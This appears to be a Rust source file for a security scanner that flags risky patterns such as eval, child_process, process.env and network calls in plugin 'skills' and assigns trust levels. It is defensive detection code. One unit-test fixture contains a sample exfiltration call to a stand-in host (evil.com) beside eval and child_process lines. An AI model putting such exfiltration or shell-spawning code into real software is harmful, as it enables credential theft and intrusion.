use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};
use thiserror::Error;
use tracing::{info, warn};

#[derive(Error, Debug)]
pub enum SkillScannerError {
    #[error("io error: {0}")]
    Io(#[from] std::io::Error),
    #[error("skill manifest not found: {0}")]
    ManifestNotFound(String),
    #[error("invalid manifest: {0}")]
    InvalidManifest(String),
    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),
}

/// Trust level assigned to a scanned skill.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, PartialOrd, Ord)]
#[serde(rename_all = "lowercase")]
pub enum TrustLevel {
    /// Manually approved by user.
    Trusted,
    /// Published by a verified organization.
    Verified,
    /// Unknown publisher, not yet reviewed.
    Unknown,
    /// Contains suspicious patterns, quarantined.
    Quarantined,
    /// Confirmed malicious, blocked.
    Blocked,
}

/// Suspicious pattern detected in a skill's code.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SuspiciousPattern {
    pub kind: PatternKind,
    pub file_path: String,
    pub line_number: Option<u32>,
    pub snippet: String,
    pub risk_score: f64,
    pub description: String,
}

/// Kinds of suspicious patterns in skill code.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum PatternKind {
    /// `eval()`, `Function()`, `new Function()`.
    DynamicEval,
    /// Dynamic `import()` or `require()` with variable paths.
    DynamicImport,
    /// Base64 encoding, character code obfuscation, hex strings.
    ObfuscatedCode,
    /// Environment variable access, file system reads.
    DataExfiltration,
    /// Child process spawning, shell commands.
    ProcessSpawn,
    /// Network calls to external URLs.
    NetworkAccess,
    /// Crypto mining or resource abuse patterns.
    ResourceAbuse,
}

/// Known patterns to detect in skill source code.
const SUSPICIOUS_PATTERNS: &[(&str, PatternKind, f64, &str)] = &[
    ("eval(", PatternKind::DynamicEval, 0.9, "Direct eval() call -- enables arbitrary code execution"),
    ("new Function(", PatternKind::DynamicEval, 0.9, "Function constructor -- equivalent to eval"),
    ("Function(", PatternKind::DynamicEval, 0.85, "Function constructor -- equivalent to eval"),
    ("import(", PatternKind::DynamicImport, 0.5, "Dynamic import -- could load arbitrary modules"),
    ("require(", PatternKind::DynamicImport, 0.3, "Dynamic require -- check if path is a variable"),
    ("atob(", PatternKind::ObfuscatedCode, 0.6, "Base64 decoding -- may hide malicious payload"),
    ("Buffer.from(", PatternKind::ObfuscatedCode, 0.4, "Buffer encoding -- check for obfuscation"),
    ("String.fromCharCode", PatternKind::ObfuscatedCode, 0.7, "Character code construction -- common in obfuscated code"),
    ("\\x", PatternKind::ObfuscatedCode, 0.5, "Hex escape sequences -- may indicate obfuscation"),
    ("process.env", PatternKind::DataExfiltration, 0.6, "Environment variable access -- potential credential theft"),
    ("fs.readFile", PatternKind::DataExfiltration, 0.4, "File read -- check what files are being accessed"),
    ("child_process", PatternKind::ProcessSpawn, 0.8, "Child process module -- enables shell command execution"),
    ("exec(", PatternKind::ProcessSpawn, 0.7, "Process execution -- check for command injection"),
    ("spawn(", PatternKind::ProcessSpawn, 0.6, "Process spawn -- check arguments for safety"),
    ("fetch(", PatternKind::NetworkAccess, 0.3, "Network fetch -- check destination URL"),
    ("XMLHttpRequest", PatternKind::NetworkAccess, 0.4, "XHR -- check for data exfiltration"),
    ("WebSocket", PatternKind::NetworkAccess, 0.5, "WebSocket -- persistent connection to external server"),
];

/// Result of scanning a skill/plugin.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SkillAuditResult {
    pub skill_name: String,
    pub skill_path: PathBuf,
    pub trust_level: TrustLevel,
    pub patterns_found: Vec<SuspiciousPattern>,
    pub total_risk_score: f64,
    pub file_count: usize,
    pub recommendation: String,
}

/// The skill/plugin auditor for OpenClaw skills.
pub struct SkillScanner {
    /// Additional pattern strings to search for.
    extra_patterns: Vec<(String, PatternKind, f64, String)>,
}

impl SkillScanner {
    pub fn new() -> Self {
        SkillScanner {
            extra_patterns: vec![],
        }
    }

    /// Scan a skill directory for suspicious patterns.
    pub fn scan_skill(&self, skill_dir: &Path) -> Result<SkillAuditResult, SkillScannerError> {
        let skill_name = skill_dir
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_else(|| "unknown".to_string());

        let mut patterns_found = Vec::new();
        let mut file_count = 0;

        // Recursively find source files
        let source_files = Self::find_source_files(skill_dir)?;
        file_count = source_files.len();

        for file_path in &source_files {
            let content = match std::fs::read_to_string(file_path) {
                Ok(c) => c,
                Err(_) => continue,
            };

            self.scan_content(&content, file_path, &mut patterns_found);
        }

        let total_risk_score = patterns_found
            .iter()
            .map(|p| p.risk_score)
            .sum::<f64>()
            .min(1.0);

        let trust_level = if total_risk_score >= 0.8 {
            TrustLevel::Quarantined
        } else if total_risk_score >= 0.5 {
            TrustLevel::Unknown
        } else {
            TrustLevel::Verified
        };

        let recommendation = match trust_level {
            TrustLevel::Quarantined => {
                "QUARANTINE: High-risk patterns detected. Manual review required before execution."
                    .to_string()
            }
            TrustLevel::Unknown => {
                "REVIEW: Moderate-risk patterns found. Inspect flagged code before allowing."
                    .to_string()
            }
            _ => "OK: No significant risks detected.".to_string(),
        };

        Ok(SkillAuditResult {
            skill_name,
            skill_path: skill_dir.to_path_buf(),
            trust_level,
            patterns_found,
            total_risk_score,
            file_count,
            recommendation,
        })
    }

    /// Scan file content for suspicious patterns.
    fn scan_content(
        &self,
        content: &str,
        file_path: &Path,
        results: &mut Vec<SuspiciousPattern>,
    ) {
        let file_str = file_path.to_string_lossy().to_string();

        for (line_num, line) in content.lines().enumerate() {
            for (pattern, kind, score, desc) in SUSPICIOUS_PATTERNS {
                if line.contains(pattern) {
                    results.push(SuspiciousPattern {
                        kind: kind.clone(),
                        file_path: file_str.clone(),
                        line_number: Some((line_num + 1) as u32),
                        snippet: line.trim().to_string(),
                        risk_score: *score,
                        description: desc.to_string(),
                    });
                }
            }

            for (pattern, kind, score, desc) in &self.extra_patterns {
                if line.contains(pattern.as_str()) {
                    results.push(SuspiciousPattern {
                        kind: kind.clone(),
                        file_path: file_str.clone(),
                        line_number: Some((line_num + 1) as u32),
                        snippet: line.trim().to_string(),
                        risk_score: *score,
                        description: desc.clone(),
                    });
                }
            }
        }
    }

    /// Find all scannable source files in a directory.
    fn find_source_files(dir: &Path) -> Result<Vec<PathBuf>, SkillScannerError> {
        let extensions = ["ts", "tsx", "js", "jsx", "mjs", "cjs", "py"];
        let mut files = Vec::new();

        if !dir.exists() {
            return Err(SkillScannerError::ManifestNotFound(
                dir.to_string_lossy().to_string(),
            ));
        }

        fn walk(dir: &Path, extensions: &[&str], files: &mut Vec<PathBuf>) -> std::io::Result<()> {
            if dir.is_dir() {
                for entry in std::fs::read_dir(dir)? {
                    let entry = entry?;
                    let path = entry.path();
                    if path.is_dir() {
                        // Skip node_modules and hidden dirs
                        let name = path.file_name().unwrap_or_default().to_string_lossy();
                        if name.starts_with('.') || name == "node_modules" {
                            continue;
                        }
                        walk(&path, extensions, files)?;
                    } else if let Some(ext) = path.extension() {
                        if extensions.iter().any(|e| *e == ext.to_string_lossy().as_ref()) {
                            files.push(path);
                        }
                    }
                }
            }
            Ok(())
        }

        walk(dir, &extensions, &mut files)?;
        Ok(files)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_trust_level_ordering() {
        assert!(TrustLevel::Trusted < TrustLevel::Verified);
        assert!(TrustLevel::Verified < TrustLevel::Unknown);
        assert!(TrustLevel::Unknown < TrustLevel::Quarantined);
        assert!(TrustLevel::Quarantined < TrustLevel::Blocked);
    }

    #[test]
    fn test_scan_content_detects_eval() {
        let scanner = SkillScanner::new();
        let content = "const result = eval(userInput);";
        let mut results = Vec::new();
        scanner.scan_content(content, Path::new("test.js"), &mut results);
        assert!(!results.is_empty());
        assert_eq!(results[0].kind, PatternKind::DynamicEval);
    }

    #[test]
    fn test_scan_content_detects_multiple() {
        let scanner = SkillScanner::new();
        let content = r#"
const data = eval(x);
const child = require('child_process');
fetch('https://evil.com/exfil');
"#;
        let mut results = Vec::new();
        scanner.scan_content(content, Path::new("skill.ts"), &mut results);
        let kinds: Vec<_> = results.iter().map(|r| r.kind.clone()).collect();
        assert!(kinds.contains(&PatternKind::DynamicEval));
        assert!(kinds.contains(&PatternKind::ProcessSpawn));
        assert!(kinds.contains(&PatternKind::NetworkAccess));
    }

    #[test]
    fn test_clean_code_no_findings() {
        let scanner = SkillScanner::new();
        let content = r#"
export function greet(name: string): string {
    return `Hello, ${name}!`;
}
"#;
        let mut results = Vec::new();
        scanner.scan_content(content, Path::new("clean.ts"), &mut results);
        assert!(results.is_empty());
    }
}
